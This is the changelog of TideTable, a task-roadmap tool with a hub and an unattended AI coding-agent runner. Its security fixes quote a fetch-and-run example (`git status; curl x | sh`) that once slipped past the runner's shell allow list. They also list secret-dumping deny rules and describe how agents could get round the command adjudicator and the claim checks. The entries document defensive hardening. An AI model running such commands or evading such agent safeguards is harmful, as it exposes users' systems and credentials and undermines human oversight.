# Changelog

All notable changes to this project are documented here.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to [Semantic Versioning](https://semver.org/spec/v2.0.0.html).

## [Unreleased]

### Fixed

- Rust hub streams recheck access before each event, including during a
  backlogged replay. The TUI checks changed grants before confirming a dialog.

### Changed

- Hub clients show roles and worker ownership. Parallel TKRun accepts
  `TKRUN_WORKER_TOKENS` for distinct bound jobs. A disposable Authentik
  rehearsal covers migration and recovery.
- Both hubs now identify a bound worker by principal, project and credential.
  Use separate credentials for concurrent workers. Finish or reset old claims
  first, or let them expire. Maintainer overrides require `--reason` and
  recovering someone else's live claim requires an explicit forced reset.
- The Python hub checks project roles against an explicit route policy.
  It rechecks subscriptions while idle and before every replayed or live
  event, closing the connection when a subscribed grant is lost.
- `tidetable run` (short form `tt run`) starts the unattended runner. `init`, `stop`, `kill` and
  `adjudicate` are also top-level commands. The `tkrun` and `overnight`
  command groups still work. Existing config, run directories, branch names and owners
  stay the same.
- The Python supervisor selects the Rust core once per run when available.
  Set `TIDETABLE_RUST` to an absolute executable path or `python` to override
  automatic selection. A missing checkout build falls back to Python.

### Added

- Insert and reorder tasks within a phase using `add` and `move` in both
  CLIs and hubs. Choose an anchor, first, last or next runnable position.
  Existing roadmaps keep numeric priority until a placement is requested.
- The Rust development binary supports `serve` and `--server`, including
  scoped credentials, live updates, sessions and stale-write conflicts.
  The library can project task and event data to PostgreSQL or SQLite.

- The standalone `tidetable-tui` binary can read and update local roadmaps without
  Python. Build with `--no-default-features` to use the CLI fallback.

- **Identity-bound hub credentials.** The dashboard issues, rotates and revokes personal and service tokens. The hub checks current project grants on each request. Enable `TK_MULTI_USER=1` after [replacing legacy tokens](docs/multi-user.md#replace-legacy-tokens).

- **`crates/tidetable-core`** implements the todo model, atomic writes, the event log and the file lock. It also answers `ready`, `next`, `list`, `deps`, `parallel` and `history` with the JSON and exit codes of the Python CLI. Tests compare `validate` and all six `agents` commands with Python, including configuration sources and edits. Rust and Python processes can work on one todo file at the same time. See `docs/rust-port.md`.
- **CLI parity tests** run Python and a local Rust development binary against saved fixtures and race two processes for one claim. The installed CLI and TKRun still use Python.
- **Local Rust commands** now handle claims, completion, human review, reset, retirement, and task and phase creation. Tests compare command output, saved roadmaps and audit events with Python.
- **Rust sidebar and Markdown export** support the same panel budgets and roadmap structure as Python. The sidebar shows local TKRun state and displays only the final name of each touched path.
- **Dates and estimates.** A task may carry `planned_start`, `estimate_minutes` and `due`, and a phase `planned_start` and `due`. `add` and `edit` take `--planned-start`, `--estimate` and `--due` (`edit` also the matching `--clear-*`), `add-phase` takes the two dates, and the hub routes take the same fields. `list --json` and `ready --json` report them when set. They are information only: `ready` and `next` ignore them. `validate` refuses a date that does not exist and warns when `due` is before `planned_start`.
- **Actual start and completion times.** The first `start` records `started_at` on a task, and `done` or `look-defer` records `completed_at`; a return to `pending` removes both. `edit --started` and `--completed` correct them, with matching `--clear-*` flags. `list --json` and `ready --json` report them when set. Tasks finished before this version have neither unless you add them.

## [0.13.0] — 2026-12-23

### Added

- The TideTable project action in Codex starts the local panel for `docs/todo.json` and prints its link in the integrated terminal.

- TideTable 0.13.0 adds a Codex desktop plugin for the right sidebar with a live local task list, phase progress and review actions. `tidetable integrations install codex` prints the setup commands.

- **Every TUI action works in hub mode.** `s` start, `d` done, `l` defer, `c` clear and `x` reject post their hub routes with one owner, and the toast matches the CLI.
- **Hub slug resolution and project picker in `tidetable tui --server`.** The slug comes from the argument, `$TIDETABLE_PROJECT`, a `slug` key in the nearest `.tidetable/config.json`, or a picker over `GET /api/projects`. It never reads git remotes.
- **Remote claim detail in the TUI.** In-progress rows show the owner, claim age and lease time left.
- **`GET /api/projects` is token-scoped.** A machine token saw only the slugs it may open; the shared `TK_API_TOKEN` saw all.
- **`tidetable edit <file> <id>`** changed a task's plan fields without hand-editing JSON: `--title`, `--goal`, `--tests`, `--complexity`, `--agent`, `--parallel-group`, repeatable `--prereq`/`--touches`/`--success` that replace the whole list, and the matching `--clear-*` flags. Status and claims were never touched; dangling, self or cyclic prerequisites were refused and nothing was written. Every edit appended one `edit` event. Also `POST /api/<slug>/edit` and `tidetable --server`.
- **Conflict list.** The hub appended every refused write to `<todo>.conflicts.jsonl`, read by `GET /api/<slug>/conflicts` and the read-only `tidetable conflicts <slug>`; nothing replayed them.
- **`GET /api/<slug>/base`** returned the hub's current event count for a slug.
- Hub routes `POST /api/<slug>/look-defer` and `look-clear`, and `tidetable --server` support for both (`look-clear --reject` sends the task back to pending).

### Fixed

- **`"*"` is no longer accepted as a project name in a machine token.** Such a token could list every project and stream every event, yet was refused everywhere else. It could not be made through the hub or `mint-token`. `"*"` still works as a scope; use `TK_API_TOKEN` for access to all projects.
- **The opencode sidebar reads `docs/todo.json` by default.** It still looked for `docs/todo-sidebars.json`, which no longer exists.
- **The docs no longer say `tkrun` never pushes.** It pushes its own run branch, never the base branch, when the config sets `push` (off by default).
- **`ready --disjoint` and `tkrun --jobs` no longer miss overlaps that are spelled differently.** `Src/a.py` and `src/a.py`, `src/x/../a.py` and `src/a.py`, `.` and any path, or `src/*.py` and `src/a.py` counted as separate, so two agents could be sent to one file. `[` stays an ordinary character. Both commands now share one rule.
- **A token for one project can no longer change another project's agent presence.** The hub kept one row per agent id, so a heartbeat, `start`, `done` or `reset` under a name used in another project took over that row. There is now one row per agent and project. `sessions.db` is rebuilt on the first write after the upgrade; an older hub cannot write to it afterwards, so delete the file if you go back. A Postgres projection needs `deploy/migrations/002_sessions_key.sql`.
- **Sending a token over plain `http://` now warns** on stderr, in the CLI, `mint-token`, `register-project`, `tkrun` and the TUI. This machine is exempt, and `TIDETABLE_ALLOW_HTTP=1` turns it off for a trusted network.
- **`mint-token --save` no longer puts the token on a `setx` command line**, where other programs could read it. It writes the same user environment variables directly.
- **`validate` finds cycles that go through phases.** Two phases that required each other, a phase that required itself, or a task that required one in a phase waiting for its own all validated clean, and their tasks never became ready. They are now errors, and `edit` refuses to create one. A file that already has such a cycle starts to fail `validate`.
- **`release` refuses a version that is not a valid git tag name**, such as `-d`, which git read as an option. `validate` warns about it. The `tag_command` in `release --json` was missing its `-m`.
- **`tidetable tui todo.json` opens that file even with `TIDETABLE_SERVER` exported.** The path was sent to the hub as a project slug. An exported server now yields to an existing file, as it does for the CLI; `--server` still wins.
- **A TUI action always goes to the todo file on screen.** Without a file argument the TUI searched again on every call, so a `todo*.json` that appeared later could receive the action. The file found first is now kept until it is gone.
- **Clicks no longer pass through the TUI's toast and connection label.** They selected the row underneath.
- **The TUI's project picker scrolls**, with the keys or the wheel, and `Ctrl+C` quits from it and from a confirm box.
- **A crash in the TUI no longer leaves mouse reporting on in the terminal.**
- **TUI error messages no longer start with `auth401:` or `auth403:`** when a hub refuses an action or the project list.
- **A same-day `tkrun` rerun no longer discards kept work.** A parallel job's worktree kept after a merge conflict or crash was force-removed, and its branch reset, when the task ran again. The old worktree and branch are now left alone; the new job uses the next free name (`tkrun/<date>-<id>-2`) and logs where the earlier work is.
- **CI now checks `tui/` and `web/`.** Formatting, clippy and the tests for the TUI on Linux and Windows, and the build and `svelte-check` for the dashboard. Only the Python suite ran before.
- **A slow hub or a stuck CLI no longer freezes the TUI.** Reads and actions run on their own thread, so keys, and `q`, always work. The footer shows an action or a slow refresh that is still waiting. Quitting before a confirmed action is answered takes a second `q`.
- **Review ticks no longer outlive what they were for.** A task that was rejected and came back, or whose criteria were edited, was still shown as "all checked, ready to clear". A tick now lasts only while the task stays in the queue and its criterion reads the same. Ticks saved by an older version are dropped once.
- **Reconnecting to the event stream no longer drops events.** An event's `id` was its row in a list re-sorted on every poll, so an event from another project in the same second could be skipped or sent twice, and an id meant something else under another `?slugs=`. The id is now the position in each project's log, like `a:120,b:0`; treat it as opaque. A numeric id from an older hub replays from the start. Each connection now reads only new events, not every log once a second.
- **Registering a project no longer breaks requests.** The registry was emptied and rewritten while requests read it, and a crash there left every request failing. The new content is now kept in `registry.json.pending` until the registry is complete, and readers use it if they find the registry torn.
- **Reading a todo file while another process saves it no longer fails on Windows.** Windows can refuse to open a file in the moment it is replaced; the read is now retried for up to 0.2 s.
- **The hub can no longer accept a stale write because an event was lost.** The stale-write check counts events, but a failed append was ignored and `TIDETABLE_EVENTS=0` turned the log off, so the count stood still. A hub write and its event are now saved together or not at all, and the hub logs its writes even with `TIDETABLE_EVENTS=0`. If either file cannot be written, it answers 503 and changes neither. A line torn by a crash no longer swallows the next event.
- **The hub answers every request.** A stuck lock, a mistyped field or a non-ASCII token closed the connection with no status. They now get a 503, 400 and 401, anything unexpected gets a 500, and the operator sees the method, path and cause on stderr. `add` over the hub also refuses an unknown `complexity` or tier, as the CLI does. Request bodies over 1 MiB are refused with a 413.
- **Breaking a stale lock can no longer let two writers in.** After a crash, two waiting commands could both judge `<file>.lock` abandoned: one took it over, then the other deleted the new lock and took it too, so an update could be lost. A holder whose lock had been broken also deleted its successor's on the way out. The lock is now re-checked and deleted in one guarded step (a short-lived `<file>.lock.guard`). Versions before this one do not use the guard, so update every machine that shares a todo file.
- **Windows: contention on the lock no longer fails with `WinError 32` or `WinError 5`.** Releasing the lock while another command was reading it raised after the write and left the lock behind until that process exited.
- **`tkrun kill` no longer kills a process that reused the runner's pid.** The pid file survives a crash or reboot, and the pid in it was tree-killed unchecked. The runner now also records its start time (`.tkrun/pid.start`), and `kill` signals only when both match. A reused pid is treated as a dead runner. If it cannot confirm the process, including a run started by an older version, it writes the `KILL` sentinel, signals nothing and exits 1.
- **`tkrun kill` stops the agents on Linux and macOS.** Agents run in their own sessions, so killing the runner's process group left them editing the worktree. The whole process tree is now killed, and a script that started the runner no longer is.
- **A runner whose state cannot be read counts as running.** `tkrun run` started a second supervisor on the same worktree, and the sidebar showed the live run as stale or stopped. `run` now refuses and names the pid file to delete if you are sure the runner is gone.
- **TKRun agents and gates no longer inherit the decision-model and lane keys.** Only the TideTable token and server were stripped, so `TIDETABLE_DECISION_*`, the names set in `adjudicator.*_env` and every lane's `reservation_key_env`, `endpoint_env` and `key_env` reached each agent, gate step and merge command. All are now stripped. The one exception is a lane's own endpoint and key on a call to that lane, because opencode reads them itself. If an agent CLI or a gate needs one of these variables, give the runner's copy a different name.
- **The TUI no longer prints a malformed hub token.** A token with a BOM, a smart quote, a space or a newline (usually a bad copy) made ureq fail with an error that quoted the whole `Authorization` header, token included, into the failure panel, a toast or stderr. `tidetable-tui` now refuses such a token at startup, naming only the kind of character and its position. Surrounding whitespace is still trimmed.
- **`tidetable tui --read-only` no longer writes the review-tick sidecar.** Saved ticks still show, and `Space` still ticks for the session, but `.tidetable/review-ticks.json` is neither created nor changed.
- **A timed-out agent can no longer hang TKRun.** After a timeout kill the runner waited for the agent's output pipe to close, with no limit; a descendant outside the killed tree (a build daemon, a detached MCP server) that inherited stdout kept it open past the task limit and the deadline, with the claim held. The runner now waits on the process and gives the pipes a few seconds to drain, then notes that something still holds them and moves on.
- **One bad request no longer kills the command adjudicator.** A non-object request, a reset connection or a verdict with a non-numeric confidence ended the service thread, after which every unlisted command was denied for the rest of the run. Each now gets a deny and the service keeps answering. A request can no longer supply its own adjudicator settings (`min_confidence`, the endpoint and key env var names); only the runner's apply.
- **A TKRun task that aborts after its claim is put back to pending.** A tracked `opencode.json`, an unwritable `--events` path or a failed stash or commit used to leave it `in_progress` for the whole lease. Its uncommitted work stays in the worktree; Ctrl-C still keeps the claim. On a hub the runner now commits before `done` or `look-defer`, so a failed commit can no longer leave the hub saying done with nothing committed.
- **`look-defer` takes the same checks as `done`.** It unblocks dependents exactly as `done` does, but skipped its claim and prerequisite checks, so any agent could park a never-started or someone else's claimed task in the look queue and unblock everything behind it. It now refuses another owner's live claim and unmet prerequisites unless `--force`, and refuses a `cancelled` or `moved` task. Also over the hub (`force` in the body; 409, 422).
- **`start` only starts `pending` or `in_progress` tasks.** It refused only `done`, so it pulled a `needs_human_look` task out of the human queue and brought `cancelled` or `moved` tasks back from retirement. The hub answers 409.
- **Breaking: `status` only retires a task.** It took any status with no claim check, so `status <id> pending` did what `reset` refuses. It now accepts only `cancelled` and `moved`, and refuses another owner's live claim unless `--force`. Use `start`, `done`, `look-defer`, `look-clear` or `reset` for the other transitions. The hub answers 400 for any other status and 409 for a live claim.
- **Docs now match the code: `needs_human_look` satisfies a prerequisite.** AGENTS.md, README and the skill said only `done` did. README now documents `look-defer`, `look-queue` and `look-clear`.
- **`tkrun stop` during a task that then failed was ignored.** The cleanup crew's loop consumed the STOP (or KILL) sentinel as its own exit condition, so the main loop never saw it and the run went on to the next task. In-task checks now only look at the sentinel; the main loop consumes it and ends the run.
- **TKRun's shell allow list no longer passes compound commands.** The lists were matched against the whole command line, and `*` matches `;`, `&&`, `|` and newlines, so `git status; curl x | sh` was allowed without asking the decision model and `ls && git push` slipped past `git push*`. Each sub-command is now checked: any one on the deny list (also behind `VAR=x`, `sudo`, `rtk` or a subshell) denies the whole command, and the fast allow needs every sub-command on the allow list as written, with no command substitution or file redirection. Anything else goes to the model.
- **`GET /api/stream` is token-scoped.** A machine token minted for one project could read every project's events, because the stream route has no slug for the auth gate to check. It now needs the `read` scope, gets only its own projects when it names none, and is refused with a 403 when `?slugs=` names one it does not hold. The shared `TK_API_TOKEN` still sees all.
- The TUI stops retrying on a hub 401 or 403 and says what to change (`token rejected · set $TIDETABLE_TOKEN`, `no access to this project`) instead of backing off forever.
- **Hub writes carry a base and a stale one is refused.** `POST /api/<slug>/start`, `/done`, `/reset` and `/status` took a `base` (the hub's event count when the caller decided) and answered `409 {"conflict": true, "task", "base", "current"}` when that task changed after it, without applying the write. A duplicate `done` still returned `already_done`.
- **`POST /api/<slug>/edit`, `/look-defer` and `/look-clear` refused a stale base too.** They answered the same `409` conflict, left the task unchanged and appended the refusal to `<todo>.conflicts.jsonl`; a request without a base was still applied, as for start, done and status. `tidetable --server edit`, `look-defer` and `look-clear` took `--base N` and otherwise fetched the base just before the write. A duplicate `look-clear` kept its plain not-in-queue 409.
- **`POST /api/<slug>/reset` no longer ran blind.** It required a `base` (428 without one) and refused another owner's live claim with a 409 unless `force` was set.
- `tidetable --server` sent `--base N` when given, else fetched the hub's current base just before the write; `reset --force` reached the hub.
- The hub drains a POST body (up to 64 KiB) before answering 401/403, so a rejected write no longer surfaces as a connection reset.

### Changed

- **`tidetable-tui` now carries the same version as the CLI.** `tui/Cargo.toml` had stayed at 0.12.0.

### Documentation

- **The integration guide no longer says `pip install tidetable`.** TideTable is not on PyPI; that name belongs to an unrelated NOAA tide-table library. Install from the repository.
- README now lists `tui`, `conflicts`, `mint-token` and `register-project`, and the guide lists every hub route. The skill, `docs/memory.md` and the layouts were brought up to 0.13.0.

## [0.12.0] — 2026-10-17

### Added

- TUI reuses the ratatui ecosystem instead of hand-rolled pieces: `tachyonfx` for the row-change fade, `tui-input` for the dialog text field, ratatui `Tabs` for the tab bar (same stack as the other clawffice apps).
- **`tidetable tui` and the `tidetable-tui` binary (`tui/`).** A ratatui front end:
  Now / Upcoming / Done / Review views, standard, side and bottom layouts that follow
  the pane shape, five vendored palettes (`--palette`, `$TIDETABLE_PALETTE`), a review
  checklist with local ticks, confirm-dialog actions (`s` start, `d` done, `l` defer, `c` clear,
  `x` reject; `--read-only` removes them) and a hub mode (`--server URL SLUG`,
  `$TIDETABLE_TOKEN`) that refreshes on the event stream, else polls, and keeps stale
  data dimmed and labelled when the hub is offline. `--tmux` splits a 40-column (side)
  or 10-row (bottom) pane. It never writes a todo file. Not part of the wheel; build
  with `cargo build --release --manifest-path tui/Cargo.toml`.
- **`GET /api/<slug>/look-queue`** on the hub (and `look-queue` in `tidetable --server`),
  the same JSON as `look-queue --json`.

- **`look-queue -v`.** Prints each queued task's success criteria as a `[ ]`
  checklist and drops a note that only points at them, so a human can read every
  pending check in one list. `--json` entries gain `goal` and `success`.
- **Default todo file.** `todo_file` is optional on every command and on
  `tkrun run|init|stop|kill|adjudicate`. Omitted, TideTable uses the `todo*.json`
  in the first of `.`, `docs/`, `.tidetable/` that has one, prints
  `Using <path>` to stderr, and errors if that directory holds more than one.
  With nothing found it prompts on a terminal and errors otherwise, so agents
  never block on input. Not applied with `--server`, where the argument is a slug.
- **Claude Code agents are adjudicated too.** With `adjudicator.enabled`, a
  `claude -p` dev agent now gets a `PreToolUse` hook (`tidetable/claude_hook.py`,
  passed with `--settings`) that sends every Bash command to the runner's
  loopback service. The hook answers `allow` or `deny` itself, so claude still
  never prompts, and it fails closed. Claude's requests are judged against
  claude's own (stricter) deny list. Previously the claude gray zone fell back to
  the static lists, so the decision model was never consulted for those tiers.
- **Cleanup crew: a failed gate gets repaired instead of parked.** When a task's
  gate fails, a repair agent (`repair.model`, default the task's own agent) gets
  the gate output and the working tree and fixes it in place, up to
  `repair.attempts` times (default 2), then the gate re-runs. Only a failure that
  survives the repair counts toward `max_consecutive_failures`. The prompt forbids
  deleting or weakening tests to get a pass. `repair.enabled: false` restores the
  old behaviour. The crew also takes a task whose agent reported FAILED, timed
  out, printed no result line, or said DONE with nothing changed: it inspects the
  partial work and finishes the task (or leaves it PARTIAL for a human).
- **`merge_resolve`: parallel jobs no longer conflict on generated files.** A job
  merge whose only conflicted paths are listed here (default `Cargo.lock` →
  `cargo update --workspace`) takes the run branch's copy, runs the command and
  commits the merge instead of failing the task.

### Fixed

- **An empty commit is not a crash.** `git status` can list a path as modified
  when nothing real changed (autocrlf worktrees), and `git commit -- <path>` then
  failed with "nothing to commit", marking a finished task `ERROR`. A path with
  nothing staged is now skipped.
- **`write_json` retries a Windows sharing violation.** `os.replace` onto a file
  another process held open raised `PermissionError` (WinError 5) and failed the
  claim; it is now retried a few times with a short back-off.

### Changed

- **The Paseo plugin is rebuilt for Paseo ≥ 0.8 (declares `>=0.11.0`).** The
  daemon rejected the old one at install: no `paseo-plugin.json`, a CommonJS
  root `client.js`/`server.js`, and a DOM panel that cannot run on Paseo's
  React Native clients. It now has `index.client.tsx` (screen, sidebar header
  item with the in-progress badge, workspace panel, Command Center item, and a
  settings screen) and `index.server.ts` (one typed `tidetable.sidebar` RPC over
  `tidetable sidebar --json`), with code under `client/`, `server/`, `shared/`.
  Settings moved from `package.json` to a host settings document edited under
  Settings → Plugins; the `TIDETABLE_*` env fallbacks are unchanged.
- **The Paseo panel lives in the right sidebar and follows the project.** It
  is an Explorer panel that finds the TideTable todo files in the open
  workspace's directory (JSON with the schema's `schema_version`, `project`
  and `phases`) and reads them locally, with a chip per file when there are
  several. The left-sidebar row is gone; the settings-driven view (a fixed todo
  or a hub project) stays as a screen in the Command Center.
- **`integrations install paseo` runs `paseo plugin install <checkout>/integrations/paseo`.**
  Paseo ≥ 0.8 does not scan a plugins directory, so the old symlink loaded
  nothing. `uninstall` runs `paseo plugin remove paseo-tidetable`, and `list`
  reads `paseo plugin ls --json`. `--paseo-dir` keeps the old link/copy
  behaviour for anyone who still needs it.

### Fixed

- **The adjudicator retries a transient decision-server fault.** A 5xx, 429 or
  refused/timed-out connection is retried (3 tries, 0.75 s steps) inside the
  same `timeout_seconds` budget, so the agent hooks' ~20 s limit still holds. A
  persistent fault, a 4xx or a bad reply still denies. Before this, one `507
  Insufficient Storage` denied a harmless command and sent the agent off to work
  around it.
- **An exported `TIDETABLE_SERVER` no longer turns a todo path into a hub
  slug.** With the server only inherited from the environment, `tidetable
  tkrun kill path/to/todo.json` run from another directory treated the path as
  a slug, resolved the repo to the cwd and wrote STOP/KILL sentinels into
  whatever repo you were standing in; the main CLI sent the path to the hub as
  an unknown slug. An env-only server (`TIDETABLE_SERVER` or
  `TASKERKEEPER_SERVER`) is now ignored when `todo_file` is an existing file,
  the rule the Paseo sidebar already used. An explicit `--server` still wins,
  and the runner's own hub-mode CLI calls now pass it explicitly.
- **The opencode adjudicator bridge now loads in any repo.** The runner pointed
  `opencode.json` at `<worktree>/integrations/opencode/tk-adjudicator.ts`, which
  only exists in TideTable's own checkout. A copy now ships in the package
  (`tidetable/bridges/`) and is used when the served repo has none.
- **The test suite ignores the developer's environment.** With
  `TIDETABLE_SERVER` exported, about a hundred tests sent temp todo paths to the
  real hub as slugs, and `tkrun kill` tests resolved their repo to the cwd and
  wrote a live KILL sentinel into the checkout's own `.overnight/`. Every test
  module now imports `tests/hermetic.py`, which strips the project's env
  namespaces and gives the run a throwaway `TIDETABLE_CONFIG_HOME`.
- **`python -m tidetable` exits 1 on a handled error.** `main()` returned 1 for
  "not found", invalid JSON, lock timeouts and remote errors without calling
  `sys.exit`, so the module form, `scripts/tidetable.py` and
  `ralph/ralph-json.sh` exited 0 beside `Error: ...`. The console script was
  unaffected.
- **The Paseo sidebar no longer sends a local todo path to a hub.** A
  `TIDETABLE_SERVER` inherited by the Paseo daemon turned a file path into an
  "unknown slug"; an env-only hub is now ignored when the todo is an existing
  file, and local reads pass `--local`. Its CLI fallback also stopped retrying
  the CLI's own `... not found` errors through `python -m`.

## [0.11.0]

### Changed

- **`overnight` is retired as a name; the runner is TKRun.** `tidetable tkrun`
  is the command and `tidetable/tkrun.py` is the module. The old name still
  works as a compatibility shim: `tidetable overnight ...` is a subparser alias,
  `import tidetable.overnight` is the same module object as `tidetable.tkrun`,
  `TKRUN_*` env vars fall back to `OVERNIGHT_*`, and a repo keeps its legacy
  `.tidetable/overnight.json` config and `.overnight/` run directory until it
  writes the new names. New on-disk names: `.tidetable/tkrun.json`, `.tkrun/`,
  branch prefix `tkrun/<date>`, worktree `<repo>-tkrun-<date>`, owner
  `tkrun-<date>`, and the agent's `TKRUN_RESULT:`/`TKRUN_SUMMARY:` markers (the
  parser still accepts the old ones).
- **A gray-zone command is adjudicated or prompted, never silently run.** With
  the adjudicator enabled the decision model settles a command on neither list,
  as before. With it disabled there is no unattended decision-maker, so opencode
  asks the person (`bash: "*": "ask"`) and `claude -p` drops `--permission-prompts
  none` and uses the asking permission mode. The static allow/deny lists are
  unchanged.

### Added

- **Live run state in the sidebar.** `tidetable sidebar` now reports a `run`
  section read from the runner's control directory (`.tkrun/`, or a legacy
  `.overnight/`): status (`running`/`finished`/`stopped`/`killed`/`stale`), the
  date, pid, branch, deadline and last log line. The new `tidetable/runs.py`
  owns that read; the opencode, Pi and Paseo sidebars show a run line/badge, and
  the hub's `GET /api/<slug>/sidebar` includes it too.

- **`tkrun run --task ID`.** Run only the named task or tasks (repeatable);
  the run ends when none of them is left to run. Composes with `--jobs`.
- **Root `docker-compose.yml` for the VPS hub.** The core API is now brought
  up from a checkout: `git pull && cp .env.example .env && mkdir -p projects &&
  docker compose up -d --build`. The compose file, the Dockerfile and the
  registry all come from git; only `.env` and `./projects` are host state. The
  old `deploy/compose.vps.yml` (a `./src` sub-checkout and a hand-maintained
  registry) is superseded.
- **Command adjudicator for the gray zone.** A command on neither the allow nor
  the deny list can now go to a decision model instead of being refused outright.
  With `adjudicator.enabled`, the runner starts a loopback decision service; the
  agent's opencode hook (`integrations/opencode/tk-adjudicator.ts`, registered
  via `execute.before`) asks it and blocks the command on a non-allow answer. The
  agent only ever learns a `host:port` — the endpoint, key and model stay in the
  supervisor's environment. It fails closed (missing config, network error, low
  confidence, unexpected verdict all deny) and logs every verdict to
  `adjudicator.jsonl`. Judge one command without a run with
  `tidetable tkrun adjudicate <todo> "<command>"`.

### Documentation

- **Attended vs. unattended runs.** The runner is now described by its mode, not
  as "overnight": attended is an interactive session under your own permissions,
  unattended is TKRun. The permission model (the static allow/deny lists, and the
  implemented `clef`/Jev adjudicator for commands on neither list) is in
  `docs/permissions.md`, with the `--jobs`/`--task`/`--follow` material folded
  into `skills/tidetable/SKILL.md`. `overnight` remains a subcommand alias and
  the on-disk names (`.tidetable/overnight.json`, `.overnight/`,
  `overnight/<date>`) are unchanged.

### Fixed

- **A crashed parallel job keeps its worktree.** An exception in a `--jobs`
  task (for example the base-branch SAFETY check) used to remove the job's
  worktree and branch with the agent's uncommitted work in it. It is now kept
  and logged as `KEEP <id>`.
- **Docs no longer recommend a shared `CARGO_TARGET_DIR` for `--jobs`.** Sharing
  one across worktrees of the same crate gave an agent compile errors from
  another worktree's artifacts.

### Fixed

- **opencode agents kept their shell.** The generated `opencode.json` used an
  allowlist (`"*": "deny"` plus allow patterns), which opencode 2.x applies to
  the shell tool itself, so even `git status` was refused. It is now a denylist.
  The `rtk` prefix is matched too, since the rtk plugin rewrites `git ...` to
  `rtk git ...` before the permission check. Only publishing (`git push`, `git
  tag`), tidetable state and secret-dumping commands are denied; local git is
  allowed because one rejected command makes opencode drop the shell for the
  whole session. An agent that commits is tolerated: the runner folds its
  commits back into the working tree.

### Added

- **`push` option.** `"push": true` pushes the run branch to `origin` when a
  run ends. The agent itself still cannot push.

### Fixed

- **TKRun ignores stale sentinels and empty leftover folders.** A `STOP` or
  `KILL` file left over from an earlier run is removed at start instead of
  ending the next run before it begins. An empty, unregistered worktree folder
  (what `git worktree remove` can leave on Windows) is reused instead of
  refused.

### Security

- **TKRun keeps secrets out of the agent.** The runner's own tidetable
  credentials (`TIDETABLE_TOKEN`, `TIDETABLE_SERVER`, `TASKERKEEPER_TOKEN`,
  `TK_API_TOKEN`) are removed from the agent's environment, and `agent_env_drop`
  hides more. The prompt now forbids printing environment variables, `.env`
  files and credentials, and `env`, `printenv`, `set`, `git config --list`,
  `cat *.env*` and the PowerShell `env:` drive are on the shell deny list.
  An `agent_commands` entry that is really `opencode run` can set
  `opencode_permissions` so the shell allow/deny lists apply to it too; before,
  such a command ran under the user's own opencode permissions.
  `opencode_extra` merges more into that generated file, e.g. to disable MCP
  servers from the global opencode config, which the bash/edit rules do not cover.

### Added

- **`tkrun run --jobs N`.** Runs up to N tasks at once, each in its own
  worktree on its own branch, merged back onto the run branch one at a time as
  they finish. Only tasks that declare `touches` and whose `touches` do not
  overlap run together; a task without `touches` runs alone. A merge conflict
  keeps the job branch and reopens the task. `parallel.jobs` sets the default
  and `parallel.job_env` adds env (e.g. a shared `CARGO_TARGET_DIR`) to agent
  and gate processes. Not yet combinable with `siblings`.
- **`tkrun run --follow`.** Echoes the agent's output to the console as it
  runs, like the old ralph scripts. On by default when attached to a terminal;
  `--no-follow` restores the quiet log-only behaviour. The transcript file is
  written either way.
- **Per-phase review in TKRun.** `review.phase` (`{enabled, model, on_fail}`)
  adds an optional read-only review that runs once, when the last task of a
  phase closes, against the phase goal and the commits made for it. It has its
  own model, independent of the per-task review, so each can be on, off or on
  a different model. `on_fail: "stop"` ends the run on a phase FAIL; the default
  logs it and carries on. New flags: `--task-review-model`, `--no-task-review`
  (aliases of `--review-model`, `--no-review`), `--phase-review-model` and
  `--no-phase-review`. The default task reviewer is now `anthropic/claude-opus-5-5`.

- **Hub-aware sidebar.** `GET /api/<slug>/sidebar?width=&height=` on
  `tidetable serve` returns the same payload as `tidetable sidebar --json`,
  and `sidebar` now works in remote mode (JSON, or the rendered text when
  `--json` is absent). The Paseo plugin gains `server` / `token` settings
  (env `TIDETABLE_SERVER` / `TIDETABLE_TOKEN`); with a server set, `todo` is a
  project slug. The token reaches the CLI through its environment, not argv.
  The OpenCode and pi sidebars already shell out to the CLI, so exporting
  `TIDETABLE_SERVER`, `TIDETABLE_TOKEN` and `TIDETABLE_TODO=<slug>` works for
  them too.
- **TKRun against a hub.** `tidetable --server URL tkrun run <slug> --repo .`
  works a hub project from a local checkout: claims, `done` and `reset` go to
  the hub; code, gates, review and commits stay on a local throwaway branch.
  Nothing of the todo file is committed or diffed locally, and the owner is
  `overnight-<date>@<host>` so two machines never share an identity.
  `tkrun init|stop|kill` take `--repo` the same way. Without a server, the
  runner now passes `--local` to its CLI calls so a stray `$TIDETABLE_SERVER`
  cannot hijack a file path.

- **Remote client mode.** `tidetable --server https://hub next <slug>`
  (or `$TIDETABLE_SERVER` / `$TIDETABLE_TOKEN`) runs the command against a
  `tidetable serve` hub instead of a local file; `todo_file` is then the
  project slug. Covers `validate next ready list parallel deps history start
  done reset status add add-phase`. Always sends this machine's owner and
  host, prints the hub's JSON, and mirrors the local exit codes. `--local`
  opts out; `convert`, `sidebar` and `release` have no hub route and are
  refused. Stdlib `urllib` only, new module `tidetable/remote.py`.

### Changed

- **TaskerKeeper is now TideTable (0.9.0).** Package `taskerkeeper/` is
  `tidetable/`; commands `tidetable` and the short `tt`; env vars
  `TIDETABLE_*`; repo config `.tidetable/`; user config
  `~/.config/tidetable/`; skill `skills/tidetable/`; distribution name
  `tidetable`. Nothing in the todo format, the `--json` output, or the
  scheduling semantics changed.
- **Compatibility, so existing agents keep working.** The `taskerkeeper`
  command, `python -m taskerkeeper` and `import taskerkeeper` (same module
  objects as `tidetable`) still work. `TASKERKEEPER_*` env vars are read as a
  fallback (the new name wins). A `.taskerkeeper/` repo dir and a
  `~/.config/taskerkeeper/` user dir apply until the new one exists; new files
  are written to the new names. `scripts/taskerkeeper.py` stays as a shim.
  The `tkrun`/`overnight` subcommands and the `TK_*` serve env vars are
  unchanged.

### Added

- **`taskerkeeper add-phase <file> --phase <id> --title <t>`.** Inserts a new
  (empty) phase: `--goal`, repeatable `--prereq` of existing phase IDs,
  `--after`/`--before` anchor (mutually exclusive, default append). IDs must
  match `MAJOR.MINOR` and be unused; nothing half-writes on rejection. Also
  `POST /api/<slug>/add-phase` on the serve API. Phase prerequisites
  immediately gate the new phase's tasks through the existing `blockers_for`
  path — no scheduling change.

- **`taskerkeeper integrations list|install|uninstall`.** Installer for the
  harness sidebars: symlinks the Paseo plugin (copy fallback), merges the
  opencode `tui.json` plugin entry (refuses non-JSON, keeps a `.bak`),
  runs `pi install`, and prints the OpenChamber folder to paste. Run from a
  checkout (`integrations/` is not packaged); `--dry-run` previews.
- **`taskerkeeper overnight run|init|stop`.** A repo-agnostic unattended
  runner, ported from a per-repo PowerShell script. Per task: claim, run the
